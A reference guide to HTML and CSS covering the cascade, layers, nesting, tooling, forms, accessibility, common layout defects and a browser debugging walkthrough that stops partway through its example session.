# HTML / CSS

## Poster

| Fact | Value |
|---|---|
| Paradigm / type system | Declarative markup plus a cascade. No type system: every declaration is checked against the property's value grammar at parse time and dropped silently if invalid; HTML structure is checked against a content model, not a type |
| Runtime or VM | The browser engine — Blink (Chromium), Gecko (Firefox), WebKit (Safari). No bytecode, no compile step: text is tokenised, parsed and rendered |
| Package and build tool | npm plus Vite; PostCSS or Lightning CSS for transforms; no build step is required to ship a page |
| Test runner | Playwright or WebdriverIO against a real engine; Vitest plus Testing Library for DOM units in jsdom or happy-dom |
| Linter | stylelint (CSS), html-validate (HTML), eslint-plugin-jsx-a11y or axe-core for accessibility |
| Formatter | Prettier — the only widely agreed CSS/HTML formatting, and it is not configurable in the ways people want |
| Debugger | Browser DevTools: Elements, Styles, Computed, Layout, Network, Rendering, Accessibility pane |
| Profiler | DevTools Performance panel with CPU throttling; Lighthouse for a lab score, CrUX for field data |
| Standards body | WHATWG (HTML Living Standard), W3C CSSWG (CSS specs published as numbered modules), W3C WAI (WCAG) |
| Release cadence | Evergreen: Chromium every 4 weeks, Firefox every 4 weeks, Safari roughly every 6-9 weeks tied to an OS release. No version to pin |
| Compatibility signal | Baseline (web-platform-dx) — "newly available" and "widely available" dates per feature; caniuse for engine-level gaps |
| Where it is used | Every web UI, most desktop shells (Electron, Tauri, WebView2), email (a decade-old subset), embedded kiosks, print via the same markup |

## Snapshot

CSS has no error channel. An unknown property or an invalid value is dropped during parsing, so a typo deletes one declaration and the page keeps rendering; the only report you get is a stylelint message or a greyed-out line in DevTools. That single design decision explains most CSS debugging: you are never told that two rules disagreed, only that some value won. The cascade decides the winner for every property — origin and importance first, then cascade layer, then specificity, then source order — and it is deterministic, so "the CSS is random" always means "I have not read the cascade order".

HTML is parsed by an error-tolerant algorithm from the WHATWG Living Standard. Bad nesting is restructured, not rejected: a `<div>` inside a `<p>` closes the paragraph, a `<table>` row outside a `<tr>` is foster-parented before the table, a stray `</div>` is ignored. That is why "it validates" and "it works" are different questions, and why the DOM in DevTools sometimes does not match the source you wrote. Content models are the closest thing HTML has to a type system, enforced only by a validator.

Memory is the garbage-collected DOM plus a style engine that recomputes, lays out and paints. The main thread is single-threaded with an event loop shared by HTML, CSS and JavaScript, so a long script delays layout and paint too. Work can leave the main thread: CSS transitions and animations of `transform`, `opacity` and `filter` run on the compositor, scrolling and some effects run there too, and Web Workers take JavaScript off-thread but cannot touch the DOM.

Nothing is built: files are served as text, and a bundler only concatenates and minifies what the browser would have fetched anyway, which is why the useful measurement is transfer bytes over the wire rather than source bytes on disk.

## Language tour

Two grammars, and it helps to hold them separately in your head.

HTML: a tokenizer (data, tag open, attribute name/value, comment, RCDATA for `<title>` and `<textarea>`) feeding a tree builder with insertion modes (`initial`, `in head`, `in body`, `in table`, `in select`, `after body`). The insertion modes are why `<tr>` alone on a page becomes a whole table — the tree builder synthesises the missing `html`, `head`, `body`, `table` and `tbody`. The "adoption agency algorithm" handles misnested formatting elements such as `<b><i></b></i>`. Void elements (`br`, `img`, `input`, `meta`, `link`) never have children.

CSS: a stylesheet is a list of rules. Each rule is a selector list plus a declaration block; each declaration is a property and a value that must match that property's grammar, which is written in the specs as `<length>`, `<color>`, `<time>`, `<custom-ident>`, `<length-percentage>`. `calc()` accepts mixed units and resolves at used-value time; `min()`, `max()` and `clamp()` compose it. A declaration with a syntax error is dropped to the next semicolon; a selector with a syntax error drops the whole rule in CSS (but only that rule — `@supports` and selector lists with one invalid entry used to drop everything, which is exactly what `:is()` and `:where()` fixed by being forgiving).

The cascade, in the order the engine applies it:

1. Origin and importance: transition declarations, user-agent important, user important, author important, animations, author normal, user normal, user-agent normal.
2. Cascade layer, within the same origin and importance band. Later layers win for normal declarations; for `!important` the order inverts, so the *earliest* layer wins.
3. Specificity per selector as a three-part tuple: ids, then classes/attributes/pseudo-classes, then types/pseudo-elements. `:where()` contributes zero; `:is()`, `:not()` and `:has()` contribute their most specific argument's.
4. Source order — the last one wins, which is why a stylesheet's import order matters more than its contents.

Then, per element, inheritance and the `initial` / `inherit` / `unset` / `revert` / `revert-layer` keywords resolve anything the cascade did not set directly. `revert-layer` is the one that matters when you are undoing a reset from inside a later layer.

Values that need registration: a custom property is an untyped token stream until `@property` gives it a `syntax`, an `initial-value` and `inherits`. Registration is what makes it animatable and what makes an invalid value fall back to the initial value instead of poisoning every consumer.

Three additions to the language change how a stylesheet is organised, and all three are in current engines — check Baseline before you build a design system that must last five years on them.

**Nesting.** A rule may contain rules. `&` refers to the parent selector and is optional in most positions, so the discipline is to write it whenever the meaning is not obvious:

```css
.card {
  padding: 1rem;

  .title { margin-block: 0 0.5rem; }            /* .card .title */
  &.is-open { border-color: oklch(60% 0.2 250); }  /* .card.is-open — & cannot be dropped here */
  & > .footer { border-block-start: 1px solid; }   /* .card > .footer */
  &:hover, &:focus-within { outline: 2px solid; }

  @media (width >= 40rem) { display: grid; }     /* at-rules nest too */
}
```

The trap is specificity: nesting resolves like `:is(parent)`, so a nested rule is *at least* as specific as its parent. `.card { .title { ... } }` is (0,2,0), not (0,1,0), and no amount of nesting gets you back down to a single class. Nest two levels deep and you have rebuilt the specificity war you were trying to escape, which is why the rule is one level of nesting for state and children, and `@layer` for everything structural.

**`@scope`** confines a rule set to a subtree, with an optional lower bound:

```css
@scope (.card) to (.card__body) {
  img { border-radius: 0.5rem; }        /* only inside .card, but not inside its body */
}
```

Inside a scope, *proximity* is compared after specificity and before source order, so the rule from the nearest ancestor scope wins. That is the property media queries never had: a component's own rules beat a distant parent's without `!important`.

**`@property`** registers a custom property with a type, so the engine can validate it, give it a fallback, and interpolate it:

```css
@property --angle {
  syntax: "<angle>";
  inherits: false;
  initial-value: 0deg;
}

.badge {
  --angle: 0deg;
  background: conic-gradient(from var(--angle), oklch(70% 0.2 250), oklch(70% 0.2 20));
  transition: --angle 400ms;
}
.badge:hover { --angle: 180deg; }        /* animates only because it is registered */
```

Unregistered, `--angle` is an opaque token stream: it cannot be transitioned, and an invalid value poisons every declaration that consumes it — which is why one broken theme variable blanks half a page.

## Project structure

```text
my-site/
├── index.html            # one <h1>, one <main>, landmarks in document order
├── about.html
├── assets/
│   ├── fonts/            # woff2 only, subset to the glyphs used
│   └── img/              # avif/webp + 2x; dimensions set in the markup
├── css/
│   ├── tokens.css        # custom properties: colour, space, type scale
│   ├── base.css          # reset, box-sizing, default typography
│   ├── layout.css        # page shell: grid areas, container widths
│   ├── components/
│   │   └── card.css      # one file per component, no page knowledge
│   └── print.css         # @media print only; print rules never live inline
├── js/
│   └── main.js           # module entry, loaded with type="module"
├── tests/
│   └── smoke.spec.js     # Playwright: each page at 360 px, asserts no overflow
├── public/               # copied verbatim: favicon, robots.txt
└── package.json
```

The folder names matter less than the dependency direction: tokens know nothing, base knows tokens, layout knows tokens, components know tokens and never know a page, pages assemble components. When a component file starts containing `body.home-page .card`, the direction has been violated and the file will be deleted by whoever next has to change the homepage.

The placement errors that cost the most time: styles in `<style>` blocks and `style="..."` attributes, where nothing can find, lint or override them and a CSP without `unsafe-inline` will refuse them; page-specific rules inside a shared component file; assets committed next to the code that references them (`css/hero.jpg`) instead of under `assets/`, so the build cannot hash or optimise them; print styles mixed into the screen stylesheet; and `@import` chains, each one a serial round trip before the first pixel can paint.

## Toolchain

```bash
# create
npm create vite@latest my-site -- --template vanilla
cd my-site && npm install

# run / build / preview
npm run dev                      # http://localhost:5173 with HMR
npm run build                    # -> dist/
npx vite preview                 # serve dist/ as built (port 4173)
npx serve dist                   # plain static server, no transforms
```

```bash
# lint and format (stylelint needs a config or it exits with a config error)
npm i -D stylelint stylelint-config-standard html-validate prettier
npx stylelint "**/*.css" --fix
npx html-validate "**/*.html"
npx prettier --check .
npx prettier --write .

# "type check": there is no type checker; validate values against the
# property grammar instead
npx csstree-validator css/            # one file or one directory
```

```bash
# test
npm i -D @playwright/test && npx playwright install
npx playwright test
npx playwright test --headed --debug        # step through in a real browser
npx playwright test --trace on              # then: npx playwright show-trace trace.zip
npx playwright screenshot --viewport-size=360,800 http://localhost:5173 shot.png
```

```bash
# accessibility and performance
npx lighthouse http://localhost:5173 --only-categories=accessibility,performance --view
npx axe http://localhost:5173 --exit            # axe-core CLI, fails CI on violations

# package: what actually ships over the wire
npm run build
du -sh dist/assets/*                    # per-file weight on disk
gzip -c dist/assets/*.css | wc -c       # transfer size, which is the number that matters

# verify the delivered artefact, not the dev server
curl -sI http://localhost:4173/ | grep -iE 'content-security-policy|cache-control'
```

```bash
# debug against a real browser, with a step-through inspector and a trace
npx playwright open http://localhost:5173
npx playwright codegen http://localhost:5173    # record a selector-stable test
```

Vite is a dev-server and build wrapper, not a requirement: a static site that is four HTML files and one CSS file should be served by any static server and needs none of it. Reach for the bundler when you need hashed filenames for cache busting, a minifier, or a TypeScript/JSX step — not because a tutorial started that way.

The build, spelled out as scripts rather than as a list of commands someone remembers. This is the no-framework version — Lightning CSS for the stylesheet, esbuild for the module graph, a small Node script for the HTML — and it produces hashed filenames so the cache headers can be `immutable`:

```json
{
  "scripts": {
    "clean": "rm -rf dist",
    "css": "lightningcss --bundle --minify --targets '>=0.25%, last 2 versions, not dead' css/app.css -o dist/assets/app.css",
    "js": "esbuild js/main.js --bundle --minify --format=esm --target=es2022 --outdir=dist/assets",
    "html": "node scripts/html.mjs",
    "build": "npm run clean && npm run css && npm run js && npm run html",
    "check": "stylelint \"**/*.css\" && html-validate \"**/*.html\" && npm run build && playwright test"
  }
}
```

`--targets` is the same browser list stylelint and Playwright should be reading, and it is the only place a browser version belongs. Verify the artefact, not the dev server, because that is the thing users download:

```bash
npm run build
find dist -type f \( -name '*.css' -o -name '*.js' \) -exec sh -c \
  'printf "%-44s %7s gz\n" "$1" "$(gzip -c "$1" | wc -c)"' _ {} \;
curl -sI http://localhost:4173/assets/app.css | grep -i cache-control
npx playwright test --project=chromium                        # run the suite against dist/
```

A realistic budget for a content site: 40 KB gzipped CSS, 60 KB gzipped JavaScript, 150 KB for the hero image, and nothing render-blocking except one stylesheet. Put the numbers in CI as an assertion — `test $(gzip -c dist/assets/app.css | wc -c) -lt 40960` — because a budget nobody checks is a wish, and print styles, `prefers-reduced-motion` blocks and `@supports` fallbacks all land in that same file.

## Idioms that matter

- Set `box-sizing: border-box` on `*, *::before, *::after` first. With `content-box`, padding and border add to the declared width, so every width you calculate by hand is wrong by the padding.
- Give a flex or grid child `min-width: 0` (or `min-height: 0`) when it must shrink. The default `min-width: auto` refuses to go below the content's intrinsic size, so long text overflows instead of wrapping.
- Grid for two dimensions, flex for one, normal flow for prose. Forcing flex onto paragraphs breaks baseline alignment and hyphenation for no gain.
- Use logical properties — `margin-inline`, `padding-block`, `inset-inline-start`, `border-start-start-radius`. One stylesheet then works in RTL without a second override file.
- Use `clamp()` for fluid type and spacing instead of a stack of media queries: fewer breakpoints and no gaps between them. `font-size: clamp(1rem, 0.9rem + 0.5vw, 1.25rem)` is the whole pattern.
- Size by content and cap by maximum: `width: 100%; max-width: 60ch` survives every viewport; a fixed pixel width does not. `ch` is the right unit for measure, `rem` for spacing.
- Keep specificity flat and single-class, and order concerns with `@layer` (reset, base, layout, components, utilities) instead of escalating selectors.
- `:where()` has zero specificity — use it for resets so anything can override. `:is()` takes the specificity of its most specific argument, so `:is(#a, .b) .c` is expensive.
- Use `aspect-ratio` with `object-fit` instead of the padding-top percentage hack; it reserves space before the image loads, which is what prevents layout shift.
- Prefer semantic elements — `<button>`, `<label for>`, `<dialog>`, `<details>` — because keyboard handling, focus management and the accessibility tree come with them. A `div` with a click handler has none of that and needs three attributes to fake one of them.
- `:has()` lets a parent react to its children: `.card:has(img) { padding-block-start: 0 }`, `form:has(input:invalid) .hint { display: block }`. It removes a whole class of JavaScript that used to add a modifier class.
- Container queries replace media queries for components. A card should respond to the width of its container, not of the viewport, because the same card sits in a sidebar and in a full-width hero.
- `text-wrap: balance` on headings (limited to a handful of lines by the engine) and `text-wrap: pretty` on body copy remove orphan words without touching the markup; `color-mix()` and `oklch()` make a palette derivable instead of hand-picked: `color-mix(in oklch, var(--brand) 20%, white)`.
- Custom properties inherit, are not validated at parse time, and cannot be animated until registered with `@property`.
- Set `scroll-margin-top` on anything that is a link target, or a sticky header will cover the heading you just scrolled to.

Before and after, for the two idioms that pay for themselves immediately.

A card grid in the float era, which is still in a lot of production CSS:

```css
/* before: floats, magic percentages, a clearfix, and a breakpoint for every stop */
.card { float: left; width: 31.5%; margin: 0 2.75% 2.75% 0; }
.card:nth-child(3n) { margin-right: 0; }
.row::after { content: ""; display: table; clear: both; }
@media (max-width: 60rem) { .card { width: 48%; } .card:nth-child(3n) { margin-right: 2.75%; } }
@media (max-width: 40rem) { .card { width: 100%; margin-right: 0; } }
```

```css
/* after: one declaration, correct at every width, no clearfix, no nth-child */
.grid { display: grid; gap: 1rem; grid-template-columns: repeat(auto-fit, minmax(min(18rem, 100%), 1fr)); }
```

The float version fails in four ways the grid version cannot: a fifth card wraps under the wrong column, `nth-child` fights dynamically inserted cards, the percentages sum to more than 100 on fractional pixels, and a long word in one card sets the width of all of them.

The same shape appears in the specificity fight, and `@layer` is the fix rather than a stronger selector:

```css
/* before: escalation that outlives its author */
.page--compact .sidebar .card { padding: 0.25rem; }
.card { padding: 0.75rem !important; }   /* where the file stops being editable */

/* after: order declared once, intent stated once */
@layer reset, base, layout, components, utilities;
@layer components { .card { padding: 1rem; } .card--compact { padding: 0.5rem; } }
```

A layer order is independent of file order, so a later file adding `@layer components` cannot beat `utilities`. The cascade was never the problem; unstated intent was.

## Common tasks, with code

A complete page that is semantic, keyboard-operable and needs no framework:

```html
<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Orders — Acme</title>
  <link rel="stylesheet" href="/css/tokens.css">
  <link rel="stylesheet" href="/css/app.css">
  <script type="module" src="/js/main.js"></script>
</head>
<body>
  <a class="skip-link" href="#main">Skip to content</a>
  <nav aria-label="Primary">
    <ul><li><a href="/orders" aria-current="page">Orders</a></li><li><a href="/invoices">Invoices</a></li></ul>
  </nav>

  <main id="main">
    <h1>Orders</h1>
    <button type="button" id="open-filters">Filters</button>
    <dialog id="filters" aria-labelledby="filters-title">
      <h2 id="filters-title">Filters</h2>
      <form method="dialog">
        <label for="status">Status</label>
        <select id="status" name="status">
          <option>Open</option><option>Paid</option><option>Cancelled</option>
        </select>
        <button value="apply">Apply</button>
        <button value="cancel" formnovalidate>Cancel</button>
      </form>
    </dialog>
  </main>
</body>
</html>
```

The `<dialog>` gets focus trapping, `Escape` to close, a backdrop and inertness of the rest of the page from `showModal()` — four behaviours you would otherwise write by hand and get wrong. `method="dialog"` closes it and sets `returnValue` to the clicked button's `value`.

```js
const dialog = document.getElementById('filters');
document.getElementById('open-filters').addEventListener('click', () => dialog.showModal());
dialog.addEventListener('close', () => {
  if (dialog.returnValue === 'apply') applyFilters(new FormData(dialog.querySelector('form')));
});
```

A card grid that is intrinsic, not breakpoint-driven:

```css
.grid {
  display: grid;
  gap: 1rem;
  grid-template-columns: repeat(auto-fit, minmax(min(18rem, 100%), 1fr));
}

.card { container-type: inline-size; container-name: card; }

.card__body { display: flex; flex-direction: column; gap: 0.5rem; }

/* the card reacts to its own width, so it works in a sidebar and in a hero */
@container card (min-width: 30rem) {
  .card__body { flex-direction: row; align-items: center; }
}
```

The `min(18rem, 100%)` inside `minmax` is the part people miss: without it, a viewport narrower than 18rem gets a horizontal scrollbar because the track cannot shrink below its minimum.

Cascade layers, in the order they should be declared — first line of the first stylesheet:

```css
@layer reset, base, layout, components, utilities;

@layer reset {
  *, *::before, *::after { box-sizing: border-box; }
  :where(body, h1, h2, h3, p, ul, figure, blockquote) { margin: 0; }
  :where(img, picture, svg) { display: block; max-width: 100%; }
}

@layer base {
  :root { color-scheme: light dark; --measure: 62ch; }
  body {
    font-family: system-ui, sans-serif;
    line-height: 1.5;
    background: light-dark(oklch(99% 0 0), oklch(18% 0.02 265));
    color: light-dark(oklch(20% 0 0), oklch(96% 0 0));
  }
  :focus-visible { outline: 3px solid oklch(60% 0.2 250); outline-offset: 2px; }
}

@layer components {
  .card { border-radius: 0.75rem; background: color-mix(in oklch, currentColor 6%, transparent); }
}

@layer utilities {
  .visually-hidden {
    position: absolute; width: 1px; height: 1px;
    clip-path: inset(50%); overflow: hidden; white-space: nowrap;
  }
}
```

Note that `@layer` order is set by the first declaration of the names, not by the order the blocks appear — which is the point: you can put `@layer components { ... }` in any file and it still loses to `utilities`.

Respecting motion preference without deleting the animation is a four-declaration block: `@media (prefers-reduced-motion: reduce)` setting `animation-duration: 0.01ms !important`, `animation-iteration-count: 1 !important`, `transition-duration: 0.01ms !important` and `scroll-behavior: auto !important` on `*, *::before, *::after`. This is the one place the `!important` is legitimate, because it must beat every component's own timing.

A Playwright test that catches the defects static review misses:

```js
import { test, expect } from '@playwright/test';

for (const path of ['/', '/orders']) {
  test(`${path} has no horizontal overflow at 360px`, async ({ page }) => {
    await page.setViewportSize({ width: 360, height: 800 });
    await page.goto(path);
    const overflow = await page.evaluate(() =>
      document.documentElement.scrollWidth - document.documentElement.clientWidth);
    expect(overflow).toBeLessThanOrEqual(1);   // 1px of rounding is tolerated
  });
}

test('dialog is keyboard-dismissable', async ({ page }) => {
  await page.goto('/orders');
  await page.getByRole('button', { name: 'Filters' }).click();
  await expect(page.getByRole('dialog')).toBeVisible();
  await page.keyboard.press('Escape');
  await expect(page.getByRole('dialog')).toBeHidden();
});
```

## Forms, validation and the constraint API

HTML forms are the one place the platform does real work with no JavaScript: a `form` with `action` and `method` submits, validates and navigates on its own. Everything below is about keeping that working while adding polish.

The constraint validation API is what the browser runs on submit, on `input.checkValidity()` and on `form.reportValidity()`: `valueMissing`, `typeMismatch`, `patternMismatch`, `tooShort`, `tooLong`, `rangeUnderflow`, `rangeOverflow`, `stepMismatch`, `badInput`, `customError`, rolled up into `validity.valid`. The attributes that drive it are `required`, `type`, `pattern` (implicitly anchored — `pattern="[0-9]{6}"` matches the whole value), `minlength`, `maxlength`, `min`, `max`, `step` and `accept`.

Two behaviours surprise people. `:invalid` matches immediately on load, so an empty `required` field is styled as an error before the user has typed anything; `:user-invalid` only matches after interaction or a submit attempt, and is the selector you want for red borders. And `form.submit()` bypasses validation entirely — `form.requestSubmit()` is the one that runs it, fires `submit`, and honours the submitter button.

```html
<form id="signup" action="/signup" method="post" novalidate>
  <fieldset>
    <legend>Account</legend>

    <p class="field">
      <label for="email">Email</label>
      <input id="email" name="email" type="email" autocomplete="email"
             required aria-describedby="email-error">
      <span class="error" id="email-error" role="alert"></span>
    </p>

    <p class="field">
      <label for="otp">One-time code</label>
      <input id="otp" name="otp" inputmode="numeric" autocomplete="one-time-code"
             pattern="[0-9]{6}" required aria-describedby="otp-error">
      <span class="error" id="otp-error" role="alert"></span>
    </p>
  </fieldset>
  <button type="submit">Create account</button>
</form>
```

```js
const form = document.getElementById('signup');

function messageFor(el) {
  const v = el.validity;
  if (v.valueMissing) return 'This field is required.';
  if (v.typeMismatch && el.type === 'email') return 'Use the form name@example.com.';
  if (v.patternMismatch) return el.dataset.patternMessage ?? 'Use the format shown.';
  if (v.tooShort) return `Use at least ${el.minLength} characters.`;
  return 'Check this value.';
}

function showError(el, message) {
  const slot = document.getElementById(el.getAttribute('aria-describedby'));
  slot.textContent = message;
  el.setAttribute('aria-invalid', String(Boolean(message)));
}

form.addEventListener('submit', (event) => {
  event.preventDefault();
  form.querySelectorAll('[aria-describedby]').forEach((el) => showError(el, ''));

  if (!form.checkValidity()) {
    const firstBad = form.querySelector(':invalid');
    showError(firstBad, messageFor(firstBad));
    firstBad.focus();          // move focus to the failure, do not just colour it
    return;
  }
  // FormData covers every named, enabled control — unchecked boxes and disabled
  // fields are absent, not false, so the server must treat absence as "unset".
  fetch(form.action, { method: 'POST', body: new FormData(form) });
});
```

The accessibility rules matter more than the styling: error text sits in a node referenced by `aria-describedby` and carries `role="alert"` so it is announced when it appears, focus moves to the first invalid control, `aria-invalid` is set and cleared, and the label is a real `label for`, never a placeholder. `autocomplete` tokens (`email`, `one-time-code`, `current-password`, `cc-number`, `address-line1`) are what let a browser or a password manager fill the form correctly, and `inputmode` picks the keyboard on mobile without changing the input type.

Never treat client validation as validation. The same rules must exist server-side, because `novalidate`, a `fetch` from a script, or curl bypasses everything above. Turn off `novalidate` only when you have your own error UI — with `novalidate` absent the browser shows its own bubble, which cannot be styled, is not announced consistently, and disappears on blur.

Two smaller wins: `<fieldset>` plus `<legend>` groups radios so a screen reader announces the group with each option, and `step="any"` on a number input whose values are not whole numbers, or the browser rejects `1.5` with a `stepMismatch` nobody can explain.

## Layout and the cascade in practice

Which layout mode applies: normal flow for prose; flexbox for one axis with content-sized children (`gap` works, `margin: auto` on a child absorbs free space); grid for two axes, overlap, named lines and areas, with `subgrid` letting a card's rows align to its siblings' rows; absolute positioning for overlays and decoration only; float only for wrapping text around a figure.

The three classic failures and what the engine is actually doing: a flex child with long content refuses to shrink because `min-width: auto` resolves to the content's min-content size; a `height: 100%` collapses because the parent's height is `auto` and percentage heights need a definite parent; margins collapse between adjacent blocks (but not inside a flex or grid container, and not across a border or padding) so the visual gap is the larger of the two, not the sum.

Worth knowing by name: `aspect-ratio` for media boxes, `object-fit: cover` instead of background-image hacks, `inset: 0` for full-bleed overlays, `position: sticky` with a `top` value and no `overflow: hidden` on any ancestor, `gap` in flexbox, `place-items`, `minmax()`, and `auto-fit` versus `auto-fill` (`auto-fit` collapses empty tracks so items stretch; `auto-fill` keeps them, leaving empty columns).

Viewport units: `svh` is the small viewport (browser chrome visible), `lvh` the large, `dvh` the dynamic one that changes as chrome animates and therefore re-lays-out during scroll on some engines. `100vh` on a phone puts content under the address bar; `min-height: 100svh` is usually the right compromise for a full-screen hero.

## Progressive enhancement and browser support

Nothing in this reference ships to one browser. The decision for each feature is one of four, and making it explicitly is cheaper than discovering it in a bug report from a three-year-old Android WebView.

| Feature class | Strategy | Why |
|---|---|---|
| Layout and visual polish (`grid`, `:has()`, container queries, `oklch()`) | Additive — write the simple fallback first, then override inside `@supports` | A missing feature degrades to a plainer page, never a broken one |
| Behaviour (`dialog`, `details`, `popover`, `inert`) | Use the element, add a small polyfill only if the fallback is unusable | The platform version is better tested than yours |
| Syntax-level language features (`@layer`, `@scope`, nesting) | Design around them for old targets, never transpile | No tool can faithfully downlevel a cascade layer |
| JavaScript API | Polyfill with `core-js` only if the code path is essential; otherwise feature-detect | Polyfills cost bytes on every load for a shrinking minority |

Feature detection, in the two forms that exist:

```css
@supports (container-type: inline-size) {
  .card { container-type: inline-size; }
  @container (min-width: 30rem) { .card__body { flex-direction: row; } }
}
```

```js
if ('showModal' in HTMLDialogElement.prototype) {
  dialog.showModal();
} else {
  location.href = '/filters';           // the no-JS, no-dialog path still works
}
if (CSS.supports('selector(:has(*))')) { document.documentElement.classList.add('has-support'); }
```

The browser list is a build input, not an opinion: `npx browserslist "defaults, not ie 11"` prints the exact versions a target string resolves to, and `--coverage` gives the audience share it covers. Below 95%, the target is wrong, not the CSS.

A `<script type="module">` is ignored by every engine that cannot parse it, which is the modern replacement for `nomodule` gymnastics: ship one module build, and let a `<noscript>` block or a plain form handle the rest. Content and navigation must work with JavaScript off — not as a moral position but because a failed script tag, an ad blocker and a corporate proxy all produce the same page.

One thing not to polyfill: features with layout semantics (`subgrid`, `@layer`, `@scope`, container queries) cannot be emulated by a PostCSS plugin — `postcss-preset-env` rewrites syntax, it does not implement behaviour, so a "polyfilled" cascade layer silently changes which rule wins.

The honest position: pick one Baseline target, write the fallback for the two or three features that carry layout, and stop reading caniuse tables for `gap` in flexbox.

## Accessibility basics

Four things account for most real failures:

1. Every control has an accessible name. A `<button>` with text has one free; an icon-only button needs `aria-label="Close"`. An `<input>` needs `<label for="id">`, a wrapping `<label>`, or `aria-label`. A placeholder is not a label — it disappears on input and fails contrast.
2. Focus is visible and in a sensible order. Never set `outline: none` without a replacement. Tab order follows DOM order, so a CSS reorder (`order`, `row-reverse`, `position: absolute`) that disagrees with the DOM produces a keyboard experience nobody can use.
3. Meaning is not carried by colour, position or sound alone. An error needs text or an icon as well as red.
4. Structure is exposed: one `<h1>`, headings in order, landmarks so a screen-reader user can jump, `<table>` with `<caption>` and `scope="col"`, and a correct `<html lang>` for pronunciation.

WCAG 2.2 (W3C Recommendation, October 2023) added criteria that show up in review: 2.4.11 Focus Not Obscured (a sticky header must not cover the focused element — `scroll-padding-top` on the scroll container), 2.5.7 Dragging Movements (a slider must have a non-drag alternative), 2.5.8 Target Size Minimum (24 by 24 CSS pixels, with exceptions for inline links and spacing), 3.3.7 Redundant Entry, and 3.3.8 Accessible Authentication (no cognitive test such as transcribing a code, with a paste-allowed password field as the usual fix). Contrast remains 4.5:1 for body text and 3:1 for large text (24 px, or 18.66 px bold) and for UI component boundaries.

Dynamic content needs a live region: `aria-live="polite"` for a cart count or a status message, `role="status"` as the shorthand, `aria-live="assertive"` only for errors that block progress. A route change in a single-page app should move focus to the new `<h1>` or announce the new page title, or a screen-reader user gets silence after every click. `inert` on background content is what `<dialog>`'s `showModal()` applies for you; applying it by hand is how you get a modal that keyboard users can tab out of.

## Top defects

| Defect | How it shows up | Fix |
|---|---|---|
| No `<meta name="viewport" content="width=device-width, initial-scale=1">` | Page renders zoomed out and tiny on a phone | Add it as the first thing in `<head>` |
| Flex child refuses to shrink | Text overflows the card, horizontal scrollbar appears | `min-width: 0` on the child |
| `box-sizing` not reset | Widths are always padding too wide; nested boxes drift | Global `border-box` rule |
| `height: 100%` with no sized ancestor | Container collapses to zero height | `min-height: 100dvh` on the container |
| Fixed height on a text container | Text clipped, or overflows at other widths | `min-height`, never `height` |
| `<button>` inside a `<form>` with no `type` | Clicking reloads the page and loses state | `type="button"` unless it submits |
| Specificity war | Rules "not applying"; `!important` spreading | Flat single-class selectors, `@layer` |
| `z-index` ignored | Element stays behind despite 9999 | Position the element, or note that an ancestor `transform`/`filter`/`opacity` made a stacking context |
| Margin collapse | Unexplained gaps between blocks | Padding, `display: flow-root`, or a flex/grid parent |
| Long unbroken string (URL, token, ID) | Horizontal scroll that no width fixes | `overflow-wrap: anywhere` on the container |
| Images with no `width`/`height` | Content jumps as images load (CLS) | Attributes or `aspect-ratio` |
| Missing `alt`, unlabelled inputs | Screen readers announce nothing; clicking a label misses | `alt` (or `alt=""` for decorative), `<label for>` |
| `outline: none` on `:focus` | Keyboard users cannot see where they are | `:focus-visible` with a visible ring |
| Colour as the only signal | Error/success indistinguishable to colour-blind users | Add text or an icon; check 4.5:1 |
| `position: fixed` moves under a `transform` ancestor | Modal drifts, backdrop misaligned | Render it outside the transformed subtree, or use `<dialog>` |
| `100vh` on mobile | Content sits under the browser chrome | `100dvh` or `100svh` |
| Late-loading webfont | Invisible or reflowing text | `font-display: swap`, preload the one face above the fold |
| Absolute positioning used for layout | Overlap appears at a width you never tested | Flex/grid for relationships, `inset` only for overlays |
| Click handler on a `<div>` | No keyboard activation, no role, no focus | Use `<button>`; a `role="button"` also needs `tabindex` and `keydown` for Enter and Space |
| Duplicate `id` | `label for`, `aria-labelledby` and `getElementById` hit the wrong node | Unique ids; classes for styling |

## Debugging

Attach by opening DevTools (F12 or Cmd-Opt-I) on the live page; for a scripted session, `npx playwright test --debug` opens the inspector with a step-through timeline, and `npx playwright show-trace trace.zip` replays network, DOM snapshots and console.

CSS has no stack trace. The substitutes, in order of usefulness: the Styles pane lists every matching rule with the losers struck through and the winner on top; "Inherited from" plus the Computed pane show where an inherited value came from and link back to the rule that set it; toggling declarations off one at a time beats reading 400 lines; the Layout pane overlays grid tracks, gaps and line names; the `:hov` checkboxes force `:hover`, `:focus-visible` and `:active` without holding a key; the Accessibility pane gives the computed role, name and description, which is the fastest way to see a broken label; the Rendering drawer has paint flashing, layout-shift regions and "Emulate prefers-reduced-motion", the only practical way to test that query.

Console one-liners that pay for themselves:

```js
getComputedStyle($0).getPropertyValue('display');   // the value that won for the selected element
$0.matches('.card');                                 // did the selector you wrote actually match
document.documentElement.scrollWidth > document.documentElement.clientWidth;  // real overflow?
[...document.querySelectorAll('*')].filter(el => el.scrollWidth > el.clientWidth);  // who is overflowing
[...document.querySelectorAll('[id]')].map(el => el.id)
  .filter((id, i, all) => all.indexOf(id) !== i);     // duplicate ids
```

The tells that identify the usual culprit. The rule is present in Styles but struck through, so a later duplicate or a higher-specificity selector won — the winner is listed above it. The page scrolls sideways but nothing looks wide — an unbroken string, or a flex child with `min-width: auto`. A `z-index` has no effect at all — the element is not positioned and not a flex/grid item, so `z-index` does not apply, or an ancestor created a stacking context with `transform`, `filter`, `will-change` or `contain`. A style "works in the browser but not on the phone" — a `@media` query with a range syntax the target engine does not support, or a device toolbar that is not actually emulating the CSS pixel ratio.

A session, because the sequence is the transferable part. The report: "on an iPhone SE the invoice table scrolls sideways and the page jumps."

1. Reproduce at the reported size before reading code: device toolbar at 375 by 667, or `npx playwright screenshot --viewport-size=375,667 http://localhost:5173/invoices.png`. Confirm the scrollbar in the built page, not just in dev — the dev server serves unminified CSS and the bug may live in the build.
2. Find the element that is actually wider than the viewport, rather than guessing which one it is:

```js
[...document.querySelectorAll('body *')]
  .filter((el) => el.getBoundingClientRect().right > document.documentElement.clientWidth + 1)
  .map((el) => `${el.tagName.toLowerCase()}.${el.className} right=${Math.round(el.getBoundingClientRect().right)}`)
  .slice(0, 10);
// ["table.invoice-table right=612", "div.table-wrap right=612", ...]
```

The outermost offender is usually the container; the innermost is the cause. Here the table is 612 px wide inside a 375 px viewport, and `.table-wrap` has `overflow-x: auto` — so the scroll should have been contained, and is not.
